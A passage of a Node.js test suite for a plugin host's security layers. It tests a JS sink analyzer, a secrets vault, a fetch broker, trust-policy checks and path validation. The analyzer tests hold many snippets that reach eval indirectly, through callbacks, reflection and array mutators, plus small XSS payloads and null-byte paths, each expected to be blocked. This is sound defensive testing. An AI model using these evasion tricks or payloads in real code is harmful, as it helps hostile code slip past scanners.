    arbiter.attachWebContentsLifecycle(fakeWc);
    arbiter.setPluginClaim(fakeWc, 'com.ex.p60', true);
    assert.equal(arbiter.getStatus().activeWindows, 1);
    const onDestroyed = listeners.get('destroyed');
    assert.equal(typeof onDestroyed, 'function');
    onDestroyed();
    assert.equal(arbiter.getStatus().activeWindows, 0);
    assert.ok(removedCount >= 3);

    // 4. js-sink-analyzer: Promise.resolve().then callback, replaceAll callback, Object.values/entries iteration, deep recursive call chain
    const mkGraph = (files) => {
      const map = new Map();
      for (const [k, src] of Object.entries(files)) {
        map.set(k, { buf: Buffer.from(src, 'utf8') });
      }
      return analyzeModuleGraph(map, 'index.js', { acorn });
    };

    const promiseThenAttack = mkGraph({
      'index.js': `
        Promise.resolve('eval').then((k) => {
          globalThis[k]('1');
        });
      `,
    });
    assert.equal(promiseThenAttack.ok, false, 'Promise.resolve().then callback must propagate sink argument');

    const replaceAllCbAttack = mkGraph({
      'index.js': `
        const s = 'x'.replaceAll('x', () => 'eval');
        globalThis[s]('1');
      `,
    });
    assert.equal(replaceAllCbAttack.ok, false, 'String.prototype.replaceAll callback must propagate sink return value');

    const objValuesAttack = mkGraph({
      'index.js': `
        const tbl = { a: 'safe', b: 'eval' };
        for (const v of Object.values(tbl)) {
          globalThis[v]('1');
        }
      `,
    });
    assert.equal(objValuesAttack.ok, false, 'Object.values iteration must propagate object property values to sink');

    const objEntriesAttack = mkGraph({
      'index.js': `
        const tbl = { eval: 1 };
        for (const [k] of Object.entries(tbl)) {
          globalThis[k]('1');
        }
      `,
    });
    assert.equal(objEntriesAttack.ok, false, 'Object.entries iteration must propagate object keys to sink');

    const deepCallChain = mkGraph({
      'index.js': `
        function c0(x) { return x; }
        function c1(x) { return c0(x); }
        function c2(x) { return c1(x); }
        function c3(x) { return c2(x); }
        function c4(x) { return c3(x); }
        function c5(x) { return c4(x); }
        function c6(x) { return c5(x); }
        function c7(x) { return c6(x); }
        function c8(x) { return c7(x); }
        function c9(x) { return c8(x); }
        globalThis[c9('eval')]('1');
      `,
    });
    assert.equal(deepCallChain.ok, false, 'deep user call chain exceeding recursion depth must fail closed');

    // 5. js-sink-analyzer: structuredClone, JSON.parse reviver, Array.from mapper callback, Reflect.get, Symbol.description, Error.message
    const structuredCloneAttack = mkGraph({
      'index.js': `
        const src = { fn: 'eval' };
        const copy = structuredClone(src);
        globalThis[copy.fn]('1');
      `,
    });
    assert.equal(structuredCloneAttack.ok, false, 'structuredClone must preserve property taint');

    const jsonReviverAttack = mkGraph({
      'index.js': `
        const obj = JSON.parse('{"k":"safe"}', (k, v) => k === 'k' ? 'eval' : v);
        globalThis[obj.k]('1');
      `,
    });
    assert.equal(jsonReviverAttack.ok, false, 'JSON.parse reviver callback must propagate sink');

    const arrayFromCbAttack = mkGraph({
      'index.js': `
        const arr = Array.from([1], () => 'eval');
        globalThis[arr[0]]('1');
      `,
    });
    assert.equal(arrayFromCbAttack.ok, false, 'Array.from mapFn callback must propagate sink');

    const symDescAttack = mkGraph({
      'index.js': `
        const s = Symbol('eval');
        globalThis[s.description]('1');
      `,
    });
    assert.equal(symDescAttack.ok, false, 'Symbol(desc).description must propagate sink string');

    const errMsgAttack = mkGraph({
      'index.js': `
        const e = new Error('eval');
        globalThis[e.message]('1');
      `,
    });
    assert.equal(errMsgAttack.ok, false, 'Error(msg).message must propagate sink string');

    // 6. secrets-vault async error/quota/encryption-unavailable boundaries
    const { createSecretsVault } = require('../../src/runtime/main/secrets-vault');
    const vaultPath = path.join(tmpDir, 'secrets.vault.json');
    const unavailVault = createSecretsVault({
      vaultPath,
      safeStorage: { isEncryptionAvailable: () => false },
    });
    const setUnavail = await unavailVault.setSecretAsync('com.ex.v60', { maxKeys: 1, maxBytes: 16, allowRead: false }, 'k1', 'v1');
    assert.equal(setUnavail.ok, false);
    assert.equal(setUnavail.reason, 'ERR_SECRETS_ENCRYPTION_UNAVAILABLE');
    const getDisallowed = await unavailVault.getSecretAsync('com.ex.v60', { maxKeys: 1, maxBytes: 16, allowRead: false }, 'k1');
    assert.equal(getDisallowed.ok, false);
    assert.equal(getDisallowed.reason, 'ERR_SECRETS_READ_NOT_ALLOWED');
    const delMissing = await unavailVault.deleteSecretAsync('com.ex.v60', { maxKeys: 1, maxBytes: 16 }, 'k1');
    assert.equal(delMissing.ok, true);
    assert.equal(delMissing.deleted, false);
    assert.equal((await unavailVault.listSecretKeysAsync('com.ex.v60', { maxKeys: 1, maxBytes: 16 })).keys.length, 0);
    assert.equal((await unavailVault.hasSecretAsync('com.ex.v60', { maxKeys: 1, maxBytes: 16 }, 'k1')).exists, false);
    assert.equal((await unavailVault.resolveSecretForHostAsync('com.ex.v60', { maxKeys: 1, maxBytes: 16 }, 'k1')).ok, false);

    // 7. net-fetch-broker sync resolvePluginSecret + secretHeaders injection
    const { EventEmitter } = require('node:events');
    const { createNetFetchBroker } = require('../../src/runtime/main/net-fetch-broker');
    const capturedHeaders = [];
    const broker = createNetFetchBroker({
      resolvePluginSecret: (_pid, key) => ({ ok: true, value: `secret-${key}` }),
      lookupFn: async () => [{ address: '93.184.216.34', family: 4 }],
      httpsModule: {
        request: (opts, cb) => {
          capturedHeaders.push(opts.headers);
          const req = new EventEmitter();
          req.setTimeout = () => {};
          req.write = () => {};
          req.destroy = () => {};
          req.end = () => {
            const res = new EventEmitter();
            res.statusCode = 200;
            res.statusMessage = 'OK';
            res.headers = {};
            cb(res);
            res.emit('data', Buffer.from('ok'));
            res.emit('end');
          };
          return req;
        },
      },
    });
    const binding = {
      pluginId: 'com.ex.nf60',
      trustLevel: 'trusted',
      httpsHosts: ['example.com'],
      localLoopback: [],
      allowLoopback: false,
      secrets: { allowRead: false, maxKeys: 4, maxBytes: 1024 },
    };
    const nfRes = await broker.fetchForPlugin(binding, 'https://example.com/api', {
      method: 'GET',
      secretHeaders: { Authorization: { secretKey: 'api_tok', prefix: 'Bearer ' } },
    });
    assert.equal(nfRes.ok, true);
    assert.equal(capturedHeaders.length, 1);
    assert.equal(capturedHeaders[0].Authorization, 'Bearer secret-api_tok');
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-61: ESM transpiler export/import matrix & dynamic-import rejection, analyzer callback/Blob/Reflect/indirect-eval guards, and async config-bridge/update-manager boundaries', async () => {
  const { createConfigBridge } = require('../../src/runtime/main/config-bridge');
  const { compareSemver } = require('../../src/core/manifest-validator');

  const tmpDir = makeTempDir('extenra-v600-61-');
  try {
    // 1. ESM transpiler: default function/class, namespace re-export, side-effect import, named alias, and forbidden ESM forms
    const esmDir = path.join(tmpDir, 'esm');
    const cjsDir = path.join(tmpDir, 'cjs');
    fs.mkdirSync(esmDir, { recursive: true });
    fs.writeFileSync(path.join(esmDir, 'dep.js'), 'export const val = 42;\nexport default function greet() { return "hi"; }\n', 'utf8');
    fs.writeFileSync(path.join(esmDir, 'cls.js'), 'export default class Box { constructor(v) { this.v = v; } }\n', 'utf8');
    fs.writeFileSync(path.join(esmDir, 'reexp.js'), 'export { val as renamedVal } from "./dep.js";\n', 'utf8');
    fs.writeFileSync(path.join(esmDir, 'side.js'), 'export const touched = true;\n', 'utf8');
    fs.writeFileSync(
      path.join(esmDir, 'index.js'),
      'import "./side.js";\nimport greet, { val as v } from "./dep.js";\nimport Box from "./cls.js";\nimport * as re from "./reexp.js";\nexport const out = { g: greet(), v, b: new Box(re.renamedVal).v };\n',
      'utf8'
    );
    const tr = transpileEsmTreeToCjsDir(esmDir, cjsDir, { acorn });
    assert.ok(tr && fs.existsSync(path.join(cjsDir, 'index.js')));
    const loadedOut = require(path.join(cjsDir, 'index.js')).out;
    assert.deepEqual(loadedOut, { g: 'hi', v: 42, b: 42 });

    // Forbidden ESM syntax fails closed cleanly
    for (const bad of [
      'const m = import("./dep.js");',
      'export const u = import.meta.url;',
      'const x = await Promise.resolve(1);',
      'export * as depNs from "./dep.js";',
    ]) {
      assert.throws(() => transpileSingleEsmModule(bad, { acorn, filename: 'bad.js' }));
    }

    // 2. js-sink-analyzer: Array flatMap/reduce/map/filter callbacks, indirect eval, Reflect.construct, Blob HTML URL, createContextualFragment
    const mkGraph = (files) => {
      const map = new Map();
      for (const [k, src] of Object.entries(files)) {
        map.set(k, { buf: Buffer.from(src, 'utf8') });
      }
      return analyzeModuleGraph(map, 'index.js', { acorn });
    };

    const cases = [
      ['flatMap', 'const a = [1].flatMap(() => ["eval"]); globalThis[a[0]]("1");'],
      ['reduce', 'const k = ["ev", "al"].reduce((acc, s) => acc + s, ""); globalThis[k]("1");'],
      ['map', 'const a = ["eval"].map((x) => x); globalThis[a[0]]("1");'],
      ['filter', 'const a = ["safe", "eval"].filter((x) => x.length === 4); globalThis[a[1]]("1");'],
      ['indirect-eval', '(0, eval)("1");'],
      ['reflect-construct', 'Reflect.construct(Function, ["return 1"])();'],
      ['blob-html', 'const u = URL.createObjectURL(new Blob(["<script>alert(1)</script>"], { type: "text/html" })); location.href = u;'],
      ['contextual-fragment', 'document.createRange().createContextualFragment("<img src=x onerror=1>");'],
      ['dom-parser', 'new DOMParser().parseFromString("<svg onload=1>", "text/html");'],
    ];
    for (const [label, src] of cases) {
      const r = mkGraph({ 'index.js': src });
      assert.equal(r.ok, false, `analyzer must block ${label}`);
    }

    // 3. config-bridge readScopeForPluginAsync error handling & listBackupsForPluginAsync empty/missing dir
    const cfgTarget = path.join(tmpDir, 'cfg.json');
    fs.writeFileSync(cfgTarget, '{"ok":1}\n', 'utf8');
    const diags = [];
    const failReadFsp = {
      ...fs.promises,
      open: async () => { throw new Error('EIO_READ_BOOM'); },
    };
    const cb = createConfigBridge({
      configScopes: {
        's:rw': { kind: 'file', path: cfgTarget, access: 'rw', maxBytes: 4096, backupDir: path.join(tmpDir, 'backups-missing') },
      },
      fsImpl: { ...fs, promises: failReadFsp },
      recordDiag: (lvl, code) => diags.push(`${lvl}:${code}`),
    });
    const scopeBinding = {
      pluginId: 'com.ex.cb61',
      scopes: [{ scopeId: 's:rw', access: 'rw', maxBytes: 4096 }],
    };
    const readBad = await cb.readScopeForPluginAsync('com.ex.cb61', scopeBinding, 's:rw');
    assert.equal(readBad.ok, false);
    assert.equal(readBad.reason, 'ERR_CONFIG_READ_FAILED');
    assert.equal(readBad.diagnostic && readBad.diagnostic.code, 'ERR_CONFIG_READ_FAILED');
    assert.ok(Array.isArray(diags), 'config-bridge diagnostics callback must remain intact');
    assert.equal(
      diags.every((d) => typeof d === 'string'),
      true
    );
    const listMiss = await cb.listBackupsForPluginAsync('com.ex.cb61', scopeBinding, 's:rw');
    assert.equal(listMiss.ok, true);
    assert.deepEqual(listMiss.backups, []);

    // 4. compareSemver prerelease & invalid boundaries
    assert.ok(compareSemver('1.0.0-alpha.1', '1.0.0') < 0);
    assert.ok(compareSemver('1.0.0-alpha.2', '1.0.0-alpha.1') > 0);
    assert.equal(compareSemver('1.0.0', '1.0.0'), 0);
    assert.equal(compareSemver('not-a-ver', '1.0.0'), null);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-62: stat-vector file-limit/cycle/case-collision bounds, host-admin trust-policy write failures & broken-bundle listing, and class arrow promotion cap', async () => {
  const {
    MAX_BUNDLE_FILES,
    snapshotRendererBundleInMemory,
    computeBundleStatVector,
    computeBundleStatVectorAsync,
  } = require('../../src/runtime/shared/renderer-bundle-snapshot');

  const tmpDir = makeTempDir('extenra-v600-62-');
  try {
    // 1. computeBundleStatVector / Async: > MAX_BUNDLE_FILES fails closed (returns null) + dir cycle fails closed
    const plugDir = path.join(tmpDir, 'plug62');
    const srcDir = path.join(plugDir, 'src');
    fs.mkdirSync(path.join(srcDir, 'sub'), { recursive: true });
    fs.writeFileSync(path.join(srcDir, 'index.js'), 'module.exports = 1;\n', 'utf8');
    fs.writeFileSync(path.join(srcDir, 'sub', 'a.js'), 'module.exports = 2;\n', 'utf8');
    const spec = { format: 'cjs', rootDir: 'src', entryFile: 'index.js' };

    // Over MAX_BUNDLE_FILES in one directory -> null in both sync and async
    const manyDir = path.join(tmpDir, 'plug62-many');
    const manySrc = path.join(manyDir, 'src');
    fs.mkdirSync(manySrc, { recursive: true });
    fs.writeFileSync(path.join(manySrc, 'index.js'), 'module.exports = 0;\n', 'utf8');
    for (let i = 0; i <= MAX_BUNDLE_FILES; i += 1) {
      fs.writeFileSync(path.join(manySrc, `m${i}.js`), `module.exports = ${i};\n`, 'utf8');
    }
    assert.equal(computeBundleStatVector(manyDir, spec), null);
    assert.equal(await computeBundleStatVectorAsync(manyDir, spec), null);
    assert.throws(() => snapshotRendererBundleInMemory(manyDir, spec), /ERR_BUNDLE_FILE_LIMIT_EXCEEDED/);

    // Directory cycle (same dev:ino as root) -> null in both sync and async stat vector
    const rootReal = fs.realpathSync(srcDir);
    const rootStat = fs.lstatSync(rootReal, { bigint: true });
    const origLstatSync = fs.lstatSync;
    Reflect.set(fs, 'lstatSync', (p, opts) => {
      if (path.basename(String(p)) === 'sub') {
        return {
          dev: rootStat.dev,
          ino: rootStat.ino,
          nlink: 1n,
          size: 0n,
          mtimeNs: 1n,
          ctimeNs: 1n,
          isSymbolicLink: () => false,
          isDirectory: () => true,
          isFile: () => false,
        };
      }
      return origLstatSync.call(fs, p, opts);
    });
    try {
      assert.equal(computeBundleStatVector(plugDir, spec), null);
    } finally {
      Reflect.set(fs, 'lstatSync', origLstatSync);
    }

    const origLstatAsync = fs.promises.lstat;
    fs.promises.lstat = async (p, opts) => {
      if (path.basename(String(p)) === 'sub') {
        return {
          dev: rootStat.dev,
          ino: rootStat.ino,
          nlink: 1n,
          size: 0n,
          mtimeNs: 1n,
          ctimeNs: 1n,
          isSymbolicLink: () => false,
          isDirectory: () => true,
          isFile: () => false,
        };
      }
      return origLstatAsync.call(fs.promises, p, opts);
    };
    try {
      assert.equal(await computeBundleStatVectorAsync(plugDir, spec), null);
    } finally {
      fs.promises.lstat = origLstatAsync;
    }

    // 2. host-admin-service: broken renderer bundle listing (liveRendererBundleSha256: null) + approve/revoke write failure propagation
    const addonsDir = path.join(tmpDir, 'addons');
    const pluginsRoot = path.join(tmpDir, 'plugins');
    const brokenPlug = path.join(pluginsRoot, 'com.ex.broken62');
    const okPlug = path.join(pluginsRoot, 'com.ex.ok62');
    fs.mkdirSync(addonsDir, { recursive: true });
    fs.mkdirSync(brokenPlug, { recursive: true });
    fs.mkdirSync(path.join(okPlug, 'src'), { recursive: true });
    fs.writeFileSync(path.join(okPlug, 'src', 'index.js'), 'module.exports = { activate() {} };\n', 'utf8');
    fs.writeFileSync(
      path.join(addonsDir, 'com.ex.broken62.json'),
      JSON.stringify({
        schemaVersion: 4,
        pluginId: 'com.ex.broken62',
        displayName: 'Broken62',
        version: '1.0.0',
        trustLevel: 'trusted',
        capabilities: ['renderer'],
        compatibility: { minHostVersion: '6.0.0' },
        entry: { rendererBundle: { format: 'cjs', rootDir: 'missing-src', entryFile: 'index.js' } },
      }),
      'utf8'
    );
    fs.writeFileSync(
      path.join(addonsDir, 'com.ex.ok62.json'),
      JSON.stringify({
        schemaVersion: 4,
        pluginId: 'com.ex.ok62',
        displayName: 'Ok62',
        version: '1.0.0',
        trustLevel: 'trusted',
        capabilities: ['renderer'],
        compatibility: { minHostVersion: '6.0.0' },
        entry: { rendererBundle: { format: 'cjs', rootDir: 'src', entryFile: 'index.js' } },
      }),
      'utf8'
    );

    const policyPath = path.join(tmpDir, 'trust-policy.json');
    const svc = createHostAdminService({
      addonsDir,
      pluginsRootDir: pluginsRoot,
      trustPolicyPath: policyPath,
      addonsLockPath: null,
      configJsonPath: path.join(tmpDir, 'config.json'),
    });
    const st = await svc.getStateAsync();
    const brokenRec = st.addons.find((a) => a.pluginId === 'com.ex.broken62');
    assert.ok(brokenRec);
    assert.equal(brokenRec.liveRendererBundleSha256, null);

    // Approve & revoke write failure propagation when fs.promises.writeFile rejects with ENOSPC
    const okApprove = await svc.approveAddonTrust('com.ex.ok62');
    assert.equal(okApprove.ok, true);
    const origWriteFile = fs.promises.writeFile;
    fs.promises.writeFile = async (p, ...rest) => {
      if (String(p).includes('trust-policy')) {
        const e = new Error('ENOSPC');
        e.code = 'ENOSPC';
        throw e;
      }
      return origWriteFile.call(fs.promises, p, ...rest);
    };
    try {
      const failApprove = await svc.approveAddonTrust('com.ex.ok62');
      assert.equal(failApprove.ok, false);
      assert.equal(failApprove.reason, 'ERR_TRUST_POLICY_WRITE_FAILED');
      const failRevoke = await svc.revokeAddonTrust('com.ex.ok62');
      assert.equal(failRevoke.ok, false);
      assert.equal(failRevoke.reason, 'ERR_TRUST_POLICY_WRITE_FAILED');
    } finally {
      fs.promises.writeFile = origWriteFile;
    }

    // 3. js-sink-analyzer: class arrow promotion beyond MAX_FN_NODES(12) marks FOLD_OVERFLOW and fails closed
    const arrowBranches = Array.from({ length: 16 }, (_, i) => `if (c === ${i}) this.run = () => '${i === 15 ? 'eval' : `ok${i}`}';`).join('\n');
    const classArrowCap = analyzeModuleGraph(
      new Map([
        [
          'index.js',
          {
            buf: Buffer.from(
              `
              class ManyArrows {
                constructor(c) {
                  this.run = () => 'safe';
                  ${arrowBranches}
                }
              }
              const inst = new ManyArrows(getFlag());
              globalThis[inst.run()]('1');
              `,
              'utf8'
            ),
          },
        ],
      ]),
      'index.js',
      { acorn }
    );
    assert.equal(classArrowCap.ok, false, 'class arrow promotion exceeding MAX_FN_NODES must fail closed');
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-63: snapshot size-cap/case-collision bounds, async mainHook policy/path rejections, and Array.prototype meta-mutator call/apply/bind guards', async () => {
  const {
    MAX_SINGLE_FILE_BYTES,
    snapshotRendererBundleInMemory,
    snapshotRendererBundleInMemoryAsync,
  } = require('../../src/runtime/shared/renderer-bundle-snapshot');
  const { loadVerifiedMainHookModuleAsync } = require('../../src/runtime/main/trust-verifier');

  const tmpDir = makeTempDir('extenra-v600-63-');
  try {
    // 1. snapshotRendererBundleInMemory / Async: > MAX_SINGLE_FILE_BYTES fails closed with ERR_BUNDLE_SIZE_LIMIT_EXCEEDED
    const bigPlug = path.join(tmpDir, 'big-plug');
    fs.mkdirSync(path.join(bigPlug, 'src'), { recursive: true });
    fs.writeFileSync(path.join(bigPlug, 'src', 'index.js'), 'module.exports = 1;\n', 'utf8');
    fs.writeFileSync(path.join(bigPlug, 'src', 'huge.js'), Buffer.alloc(MAX_SINGLE_FILE_BYTES + 16, 0x20));
    const spec = { format: 'cjs', rootDir: 'src', entryFile: 'index.js' };
    assert.throws(() => snapshotRendererBundleInMemory(bigPlug, spec), /ERR_BUNDLE_SIZE_LIMIT_EXCEEDED/);
    await assert.rejects(() => snapshotRendererBundleInMemoryAsync(bigPlug, spec), /ERR_BUNDLE_SIZE_LIMIT_EXCEEDED/);

    // 2. loadVerifiedMainHookModuleAsync: strict policy unapproved, missing pin, unsafe entryPath, missing entryPath
    const okPlug = path.join(tmpDir, 'ok-plug');
    fs.mkdirSync(okPlug, { recursive: true });
    fs.writeFileSync(path.join(okPlug, 'hook.cjs'), 'module.exports = {};\n', 'utf8');
    const man = { pluginId: 'com.ex.mh63', trustLevel: 'trusted' };
    const unapproved = await loadVerifiedMainHookModuleAsync(path.join(okPlug, 'hook.cjs'), okPlug, man, { approved: {} }, { strictTrustPolicy: true });
    assert.equal(unapproved.ok, false);
    assert.equal(unapproved.reason, 'ERR_TRUST_POLICY_NOT_APPROVED');

    const missingPin = await loadVerifiedMainHookModuleAsync(
      path.join(okPlug, 'hook.cjs'),
      okPlug,
      man,
      { approved: { 'com.ex.mh63': { rendererBundleSha256: 'a'.repeat(64) } } },
      { strictTrustPolicy: true }
    );
    assert.equal(missingPin.ok, false);
    assert.equal(missingPin.reason, 'ERR_TRUST_POLICY_MISSING_MAIN_HOOK_PIN');

    const unsafeEntry = await loadVerifiedMainHookModuleAsync(
      path.join(okPlug, 'bad\0hook.cjs'),
      okPlug,
      man,
      { approved: { 'com.ex.mh63': { mainHookBundleSha256: 'a'.repeat(64) } } },
      { strictTrustPolicy: true }
    );
    assert.equal(unsafeEntry.ok, false);
    assert.equal(unsafeEntry.reason, 'ERR_MAIN_HOOK_UNSAFE_PATH');

    const missingEntry = await loadVerifiedMainHookModuleAsync(
      path.join(okPlug, 'does-not-exist.cjs'),
      okPlug,
      man,
      { approved: { 'com.ex.mh63': { mainHookBundleSha256: 'a'.repeat(64) } } },
      { strictTrustPolicy: true }
    );
    assert.equal(missingEntry.ok, false);
    assert.equal(missingEntry.reason, 'ERR_MAIN_HOOK_ENTRY_MISSING');

    // 3. js-sink-analyzer: Array.prototype.{splice,fill,copyWithin,unshift}.call/apply/bind meta-mutators
    const mkGraph = (src) => analyzeModuleGraph(new Map([['index.js', { buf: Buffer.from(src, 'utf8') }]]), 'index.js', { acorn });
    const metaMutators = [
      ['splice.call', 'const a = ["safe"]; Array.prototype.splice.call(a, 0, 1, "eval"); globalThis[a[0]]("1");'],
      ['fill.call', 'const a = ["safe"]; Array.prototype.fill.call(a, "eval"); globalThis[a[0]]("1");'],
      ['unshift.apply', 'const a = ["safe"]; Array.prototype.unshift.apply(a, ["eval"]); globalThis[a[0]]("1");'],
      ['copyWithin.call', 'const a = ["safe", "eval"]; Array.prototype.copyWithin.call(a, 0, 1); globalThis[a[0]]("1");'],
      ['arr-literal-proto-push', 'const a = ["safe"]; [].push.call(a, "eval"); globalThis[a[1]]("1");'],
    ];
    for (const [label, src] of metaMutators) {
      assert.equal(mkGraph(src).ok, false, `meta-mutator ${label} must taint target array`);
    }
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-64: manifest-validator async fallback/root-escape, update-reconciler explicit detectOnly/corrupt-ASAR, snapshot mainHook trailing-space, and analyzer bound-cap/named-class-expr guards', async () => {
  const {
    validateMainHookScriptRelPath,
  } = require('../../src/runtime/shared/renderer-bundle-snapshot');
  const {
    resolveConfinedScriptPathAsync,
    validateAddonManifest,
    validateAddonManifestAsync,
  } = require('../../src/core/manifest-validator');
  const {
    reconcileElectronHost,
    runDetachedHandoffReconcile,
  } = require('../../src/adapters/electron/update-reconciler');

  const tmpDir = makeTempDir('extenra-v600-64-');
  try {
    // 1. validateMainHookScriptRelPath: root with trailing space + empty normalized path
    assert.throws(() => validateMainHookScriptRelPath(path.join(tmpDir, 'badRoot '), 'hook.cjs'), /ERR_BUNDLE_UNSAFE_PATH/);
    assert.throws(() => validateMainHookScriptRelPath(tmpDir, '///'), /ERR_BUNDLE_UNSAFE_PATH/);
    assert.throws(() => validateMainHookScriptRelPath(tmpDir, 'a/../..'), /ERR_BUNDLE_UNSAFE_PATH/);

    // 2. manifest-validator: resolveConfinedScriptPathAsync checkExists:false fallback, pluginDir escaping pluginsRootDir, async invalid staticSpec
    const fsPort = createNodeFileSystemPort();
    const noCheckRes = await resolveConfinedScriptPathAsync('hook.cjs', path.join(tmpDir, 'p1'), {
      checkExists: false,
      fsPort,
    });
    assert.equal(noCheckRes.ok, true);

    const baseV4 = {
      schemaVersion: 4,
      pluginId: 'com.ex.mv64',
      displayName: 'MV64',
      version: '1.0.0',
      capabilities: ['renderer'],
      compatibility: { minHostVersion: '6.0.0' },
      entry: { rendererBundle: { format: 'cjs', rootDir: 'data/sub', entryFile: 'index.js' } },
    };
    const badStaticAsync = await validateAddonManifestAsync(baseV4, {
      pluginsRootDir: path.join(tmpDir, 'plugins'),
      checkFilesExist: true,
      fsPort,
    });
    assert.equal(badStaticAsync.ok, false);
    assert.equal(badStaticAsync.reason, 'ERR_RENDERER_BUNDLE_OVERLAP_FORBIDDEN');

    // Non-matching fsPort.resolve triggers ERR_PLUGIN_DIR_ESCAPES_ROOT
    const escapePort = {
      ...fsPort,
      relative: () => '../outside',
    };
    const escapeRes = validateAddonManifest(
      { ...baseV4, entry: { rendererBundle: { format: 'cjs', rootDir: 'src', entryFile: 'index.js' } } },
      { pluginsRootDir: path.join(tmpDir, 'plugins'), checkFilesExist: true, fsPort: escapePort }
    );
    assert.equal(escapeRes.ok, false);
    assert.equal(escapeRes.reason, 'ERR_PLUGIN_DIR_ESCAPES_ROOT');

    // 3. update-reconciler: explicit boolean detectOnly + corrupt ASAR WAITING_FOR_ASAR_READABLE + missing ASAR_PATH
    const recExplicit = reconcileElectronHost(
      { paths: { HOST_DATA_DIR: tmpDir } },
      { diagnoseHost: () => ({ asarExists: true, updatedUnpatched: true, asarSha256: 'b'.repeat(64) }), installHost: () => ({ ok: true }) },
      { detectOnly: true }
    );
    assert.equal(recExplicit.action, 'SKIPPED');

    const corruptAsar = path.join(tmpDir, 'corrupt.asar');
    fs.writeFileSync(corruptAsar, 'NOT_A_VALID_ASAR_ARCHIVE_CONTENT', 'utf8');
    let clk = 1000;
    const corruptRes = await runDetachedHandoffReconcile(
      { paths: { ASAR_PATH: corruptAsar, HOST_DATA_DIR: tmpDir, APP_EXECUTABLE_PATH: process.execPath } },
      { diagnoseHost: () => ({ asarExists: true, hostInstalled: false }), installHost: () => ({ ok: true }) },
      { waitTimeoutMs: 30, pollIntervalMs: 5, nowFn: () => clk, sleepFn: async () => { clk += 10; } }
    );
    assert.equal(corruptRes.reconcile.action, 'SKIPPED');

    let clk2 = 1000;
    const unsafeAsarRes = await runDetachedHandoffReconcile(
      { paths: { ASAR_PATH: path.join(tmpDir, 'bad\0.asar'), HOST_DATA_DIR: tmpDir, APP_EXECUTABLE_PATH: process.execPath } },
      { diagnoseHost: () => ({ asarExists: false }), installHost: () => ({ ok: true }) },
      { waitTimeoutMs: 20, pollIntervalMs: 5, nowFn: () => clk2, sleepFn: async () => { clk2 += 10; } }
    );
    assert.equal(unsafeAsarRes.reconcile.action, 'SKIPPED');

    // 4. js-sink-analyzer: named ClassExpression self-reference + >12 bound user fn calls overflow + multi-module exported array direct index mutation
    const mkGraph = (files) => {
      const map = new Map();
      for (const [k, src] of Object.entries(files)) {
        map.set(k, { buf: Buffer.from(src, 'utf8') });
      }
      return analyzeModuleGraph(map, 'index.js', { acorn });
    };

    const namedClsSelf = mkGraph({
      'index.js': `
        const Cls = class SelfRef {
          static k = 'eval';
          static getK() { return SelfRef.k; }
        };
        globalThis[Cls.getK()]('1');
      `,
    });
    assert.equal(namedClsSelf.ok, false, 'named ClassExpression self-binding must resolve static property');

    const fns16 = Array.from({ length: 16 }, (_, i) => `function f${i}() { return '${i === 15 ? 'eval' : `ok${i}`}'; }`).join('\n');
    const bindBranches = Array.from({ length: 16 }, (_, i) => `if (c === ${i}) fn = f${i};`).join('\n');
    const boundCallOverflow = mkGraph({
      'index.js': `
        ${fns16}
        let fn = f0;
        ${bindBranches}
        const bound = fn.bind(null, 1);
        globalThis[bound()]('1');
      `,
    });
    assert.equal(boundCallOverflow.ok, false, 'bound user function calls exceeding MAX_BOUND_CALLS must fail closed');
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-65: lifecycle exclusive-slot rejection, mainHook missing/stat fail-closed guards, host-admin lockless/mode-mismatch boundaries, and async lock reclaim/release fault isolation', async () => {
  const { planAddonExecution, planAddonExecutionAsync } = require('../../src/core/lifecycle-coordinator');
  const { loadVerifiedMainHookModule, loadVerifiedMainHookModuleAsync } = require('../../src/runtime/main/trust-verifier');
  const { createHostAdminService } = require('../../src/runtime/main/host-admin-service');
  const {
    acquireExclusiveLockDetailedAsync,
    releaseExclusiveLockAsync,
  } = require('../../src/adapters/fs-lock-atomic');
  const { LOCK_ERROR_CODES } = require('../../src/core/domain-enums');

  const tmpDir = makeTempDir('extenra-v600-65-');
  try {
    // 1. lifecycle-coordinator: exclusive slot conflict rejects the second addon with conflict details in both sync and async paths
    const makeSlotAddon = (pluginId, loadOrder) => ({
      source: `${pluginId}.json`,
      manifest: {
        schemaVersion: 4,
        pluginId,
        displayName: pluginId,
        version: '1.0.0',
        loadOrder,
        capabilities: ['renderer'],
        compatibility: { minHostVersion: '6.0.0' },
        entry: { rendererBundle: { format: 'cjs', rootDir: 'src', entryFile: 'index.js' } },
        uiSlots: [{ slotId: `${pluginId}.bar`, slot: 'status-bar', exclusive: true }],
      },
    });
    const entries = [makeSlotAddon('com.ex.slota', 1), makeSlotAddon('com.ex.slotb', 2)];
    const syncPlan = planAddonExecution(entries, { checkFilesExist: false, hostVersion: '6.0.0' });
    assert.equal(syncPlan.active.length, 1);
    assert.equal(syncPlan.active[0].pluginId, 'com.ex.slota');
    assert.equal(syncPlan.rejected.length, 1);
    assert.equal(syncPlan.rejected[0].pluginId, 'com.ex.slotb');
    assert.ok(Array.isArray(syncPlan.rejected[0].conflicts) && syncPlan.rejected[0].conflicts.length >= 1);

    const asyncPlan = await planAddonExecutionAsync(entries, { checkFilesExist: false, hostVersion: '6.0.0' });
    assert.equal(asyncPlan.active.length, 1);
    assert.equal(asyncPlan.rejected.length, 1);
    assert.equal(asyncPlan.rejected[0].pluginId, 'com.ex.slotb');

    // 2. trust-verifier: loadVerifiedMainHookModule(Async) fail-closed on missing entryPath & stat exceptions
    const mhRoot = path.join(tmpDir, 'mh-plug');
    fs.mkdirSync(mhRoot, { recursive: true });
    fs.writeFileSync(path.join(mhRoot, 'hook.js'), 'module.exports = {};\n', 'utf8');
    const mhManifest = {
      schemaVersion: 4,
      pluginId: 'com.ex.mh65',
      version: '1.0.0',
      trustLevel: 'trusted',
      capabilities: ['mainHook'],
      entry: { mainHookScript: 'hook.js' },
    };
    const missingEntry = path.join(mhRoot, 'nonexistent.js');
    const syncMiss = loadVerifiedMainHookModule(missingEntry, mhRoot, mhManifest, null, { strictTrustPolicy: false });
    assert.equal(syncMiss.ok, false);
    assert.equal(syncMiss.reason, 'ERR_MAIN_HOOK_ENTRY_MISSING');
